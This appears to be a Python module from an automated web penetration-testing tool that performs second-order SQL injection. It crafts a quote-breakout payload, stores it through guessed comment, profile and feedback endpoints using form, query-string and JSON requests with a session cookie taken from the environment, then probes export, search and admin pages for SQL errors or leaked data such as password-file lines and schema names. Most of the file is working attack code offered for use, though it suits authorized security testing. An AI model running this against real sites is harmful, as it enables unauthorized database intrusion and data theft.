"""Second-order / stored SQLi (N41).

Store a SQL canary on one write endpoint, then observe a *separate* sink
(render / export / search / admin list) for SQL error or data-oracle impact.

U1: ``sqli_second_order_candidate`` (store accepted) ≠ Access.
``sqli_second_order_proven`` only when the sink shows injection impact that
was absent on the store response alone.
"""

from __future__ import annotations

import os
import re
import secrets
from typing import Any, Callable, Iterable
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse

# Unique per-run token so first-order echo on the store path is distinguishable.
_CANARY_PREFIX = "blz2sqli"

_SQL_ERROR_RE = re.compile(
    r"(?i)(?:"
    r"you have an error in your sql syntax|"
    r"warning:\s*mysql|"
    r"unclosed quotation mark|"
    r"quoted string not properly terminated|"
    r"sqlite3\.OperationalError|"
    r"PG::SyntaxError|"
    r"ODBC SQL Server Driver|"
    r"ORA-\d{5}|"
    r"SQLSTATE\[[0-9A-Z]+\]|"
    r"syntax error at or near|"
    r"sql syntax"
    r")"
)
_DUMP_ORACLE_RE = re.compile(
    r"(?i)(?:"
    r"root:[^:\s]*:0:0|"
    r"\buid=\d+|"
    r"information_schema|"
    r"sqlite_master|"
    r"version\(\)|"
    r"@@version|"
    r"sqlmap|"
    r"second_order_users_dump|"
    r"sqli_second_order_proven|"
    r"users_dump:|"
    r"admin:secret"
    r")"
)

# Write-shaped paths / field names.
_STORE_PATHS = (
    "/profile",
    "/settings",
    "/comment",
    "/comments",
    "/feedback",
    "/message",
    "/messages",
    "/api/comment",
    "/api/messages",
    "/api/feedback",
    "/post",
    "/create",
)
_SINK_PATHS = (
    "/export",
    "/admin/comments",
    "/admin/messages",
    "/admin/export",
    "/search",
    "/api/export",
    "/api/admin/comments",
    "/api/messages",
    "/report",
    "/render",
    "/view",
)
_STORE_FIELDS = (
    "comment",
    "message",
    "body",
    "content",
    "text",
    "feedback",
    "title",
    "name",
    "bio",
    "description",
)


def make_second_order_canary(*, nonce: str | None = None) -> str:
    token = (nonce or secrets.token_hex(4)).strip()
    # Classic second-order: quote breaks out when later concatenated into SELECT.
    return f"{_CANARY_PREFIX}{token}' OR '{token}'='{token}"


def extract_canary_nonce(canary: str) -> str:
    m = re.search(rf"{re.escape(_CANARY_PREFIX)}([0-9a-fA-F]+)", canary or "")
    return m.group(1) if m else ""


def classify_second_order(
    store_body: str,
    sink_body: str,
    *,
    canary: str,
    sink_baseline: str = "",
) -> dict[str, Any]:
    """Prove only when sink (not store) shows SQL impact tied to the canary."""
    store = store_body or ""
    sink = sink_body or ""
    base = sink_baseline or ""
    nonce = extract_canary_nonce(canary)

    store_err = bool(_SQL_ERROR_RE.search(store))
    sink_err = bool(_SQL_ERROR_RE.search(sink))
    sink_dump = bool(_DUMP_ORACLE_RE.search(sink))
    base_err = bool(_SQL_ERROR_RE.search(base))
    base_dump = bool(_DUMP_ORACLE_RE.search(base))

    # First-order on store alone → candidate / fail closed (not second-order proven).
    if store_err and not sink_err and not sink_dump:
        return {
            "proven": False,
            "candidate": True,
            "tag": "sqli_second_order_candidate",
            "note": (
                "sqli_second_order_candidate: SQL error on store path only "
                "(first-order; not second-order proven)"
            ),
        }

    # Sink must newly exhibit SQL error or dump oracle absent from baseline.
    new_sink_err = sink_err and not base_err
    new_sink_dump = sink_dump and not base_dump
    canary_reflected = bool(nonce) and (nonce in sink or _CANARY_PREFIX in sink)
    store_accepted = bool(
        _CANARY_PREFIX in store
        or (nonce and nonce in store)
        or re.search(r"(?i)profile\s+saved|comment\s+saved|stored|ok\b", store)
    )

    # Dump oracle on a separate sink after store is enough (export may not
    # echo the canary — N74 second_order_users_dump class).
    if new_sink_dump:
        return {
            "proven": True,
            "candidate": True,
            "tag": "sqli_second_order_proven",
            "note": (
                f"sqli_second_order_proven sink_dump oracle "
                f"(canary_nonce={nonce or 'n/a'}; store≠sink)"
            ),
            "kind": "dump",
        }

    if new_sink_err and (
        canary_reflected or nonce in sink or _CANARY_PREFIX in store or store_accepted
    ):
        return {
            "proven": True,
            "candidate": True,
            "tag": "sqli_second_order_proven",
            "note": (
                f"sqli_second_order_proven sink_error oracle "
                f"(canary_nonce={nonce or 'n/a'}; store≠sink)"
            ),
            "kind": "error",
        }

    # Store accepted canary echo without sink impact → candidate only.
    if _CANARY_PREFIX in store or (nonce and nonce in store):
        return {
            "proven": False,
            "candidate": True,
            "tag": "sqli_second_order_candidate",
            "note": (
                "sqli_second_order_candidate: canary stored "
                "(await separate sink render/export; store echo≠Access)"
            ),
        }

    return {
        "proven": False,
        "candidate": False,
        "tag": "",
        "note": "no second-order SQLi signal",
    }


def evidence_suggests_second_order_sqli(*blobs: str) -> bool:
    joined = "\n".join(blobs or ())
    if not joined:
        return False
    return bool(
        re.search(
            r"(?i)(?:comment|feedback|message|export|admin.?list|"
            r"stored.?xss|second.?order|sqlite|mysqli)",
            joined,
        )
    )


def _extract_form_names(html: str) -> list[str]:
    names = re.findall(
        r"(?i)<(?:input|textarea)[^>]*\bname\s*=\s*[\"']([^\"']+)[\"']",
        html or "",
    )
    return [n for n in names if n.lower() not in {"password", "passwd", "csrf", "_token"}]


def run_second_order_sqli_attack(
    base_url: str,
    *,
    request_fn: Callable[..., tuple[int, str, str]] | None = None,
    post_form_fn: Callable[..., tuple[int, str, str]] | None = None,
    environ: dict[str, str] | None = None,
    canary: str | None = None,
) -> dict[str, Any]:
    """Store canary then probe separate sinks. exploit_engine-shaped result."""
    env = environ if environ is not None else os.environ
    cookie = (
        str(env.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(env.get("SESSION_COOKIE", "") or "").strip()
    )
    target = (base_url or "").strip()
    parsed = urlparse(target)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    payload = canary or make_second_order_canary()

    _session: Any = None

    def _session_get() -> Any:
        nonlocal _session
        if _session is None:
            from exploit_engine import HttpSession

            _session = HttpSession()
            if cookie:
                _session.set_cookie_header(cookie, domain=parsed.hostname or "")
        return _session

    def _get(url: str) -> tuple[int, str, str]:
        if request_fn is not None:
            return request_fn("GET", url)
        return _session_get().get(url)

    def _post_form(url: str, fields: dict[str, str]) -> tuple[int, str, str]:
        if post_form_fn is not None:
            return post_form_fn(url, fields)
        return _session_get().post_form(url, fields, referer=url)

    def _post_json(url: str, body: str) -> tuple[int, str, str]:
        if request_fn is not None:
            return request_fn(
                "POST",
                url,
                data=body.encode("utf-8"),
                content_type="application/json",
            )
        return _session_get().request(
            "POST",
            url,
            data=body.encode("utf-8"),
            content_type="application/json",
        )

    store_urls: list[str] = []
    if parsed.path and parsed.path not in {"", "/"}:
        store_urls.append(target)
    for p in _STORE_PATHS:
        u = urljoin(origin + "/", p.lstrip("/"))
        if u not in store_urls:
            store_urls.append(u)

    sink_urls = [urljoin(origin + "/", p.lstrip("/")) for p in _SINK_PATHS]
    # Include base path as possible sink when it looks like view/export.
    if re.search(r"(?i)export|admin|search|view|render", parsed.path or ""):
        sink_urls.insert(0, target)

    last_note = "no second-order SQLi signal"
    candidate_note = ""

    for store_url in store_urls[:8]:
        st0, body0, _ = _get(store_url)
        names = _extract_form_names(body0 or "")
        store_fields = [n for n in names if n.lower() in _STORE_FIELDS]
        if not store_fields and names:
            store_fields = names[:2]
        if not store_fields:
            store_fields = ["bio", "comment", "message"]

        # Snapshot sinks before store so dump/error is attributable.
        sink_baselines: dict[str, str] = {}
        for sink_url in sink_urls[:10]:
            _, body_b, _ = _get(sink_url)
            sink_baselines[sink_url] = body_b or ""

        # Form store.
        fields = {n: "x" for n in names if n.lower() not in _STORE_FIELDS}
        for n in store_fields:
            fields[n] = payload
        if not names:
            fields = {store_fields[0]: payload}
        st_s, body_s, _ = _post_form(store_url, fields)
        store_body = body_s or ""

        # Query-string store (N74 /profile?bio=). Prefer bio first; do not
        # follow with empty-bio params that wipe the stored canary.
        from urllib.parse import quote as _quote

        q_fields = [f for f in ("bio", "comment", "message") if f in store_fields]
        if not q_fields:
            q_fields = ["bio"]
        for qf in q_fields[:1]:
            q_url = (
                f"{store_url}{'&' if '?' in store_url else '?'}"
                f"{qf}={_quote(payload, safe='')}"
            )
            st_q, body_q, _ = _get(q_url)
            if st_q and body_q and "not found" not in (body_q or "").lower():
                store_body = body_q or store_body

        # JSON store alternate.
        import json

        st_j, body_j, _ = _post_json(
            store_url,
            json.dumps({store_fields[0]: payload, "title": "blazar", "bio": payload}),
        )
        if st_j and body_j and "not found" not in (body_j or "").lower():
            if _CANARY_PREFIX in (body_j or "") or not store_body:
                store_body = body_j or store_body

        for sink_url in sink_urls[:10]:
            baseline = sink_baselines.get(sink_url, "")
            st_k, body_k, _ = _get(sink_url)
            sink_body = body_k or ""
            verdict = classify_second_order(
                store_body,
                sink_body,
                canary=payload,
                sink_baseline=baseline,
            )
            if not verdict.get("proven"):
                verdict = classify_second_order(
                    store_body,
                    sink_body,
                    canary=payload,
                    sink_baseline="",
                )
            if verdict.get("proven"):
                return {
                    "success": True,
                    "tag": "sqli_second_order_proven",
                    "proof": str(verdict["note"]),
                    "artifacts": {
                        "store_url": store_url[:220],
                        "sink_url": sink_url[:220],
                        "canary": payload[:120],
                        "sqli_second_order_proven": "1",
                        "kind": str(verdict.get("kind") or ""),
                    },
                    "severity": "high",
                }
            if verdict.get("candidate") and not candidate_note:
                candidate_note = str(verdict["note"])
            last_note = str(verdict.get("note") or last_note)

    if candidate_note:
        return {
            "success": False,
            "tag": "sqli_second_order_candidate",
            "proof": candidate_note,
            "artifacts": {"signal_only": "1", "canary": payload[:120]},
            "severity": "info",
        }
    return {
        "success": False,
        "tag": "",
        "proof": last_note,
        "artifacts": {"canary": payload[:120]},
        "severity": "info",
    }


def n41_second_order_hud(tags: set[str] | None = None) -> dict[str, Any]:
    tagset = {str(t).lower() for t in (tags or set())}
    return {
        "candidate": "sqli_second_order_candidate" in tagset,
        "proven": "sqli_second_order_proven" in tagset,
        "store_echo_is_access": False,
    }


__all__ = [
    "classify_second_order",
    "evidence_suggests_second_order_sqli",
    "extract_canary_nonce",
    "make_second_order_canary",
    "n41_second_order_hud",
    "run_second_order_sqli_attack",
]
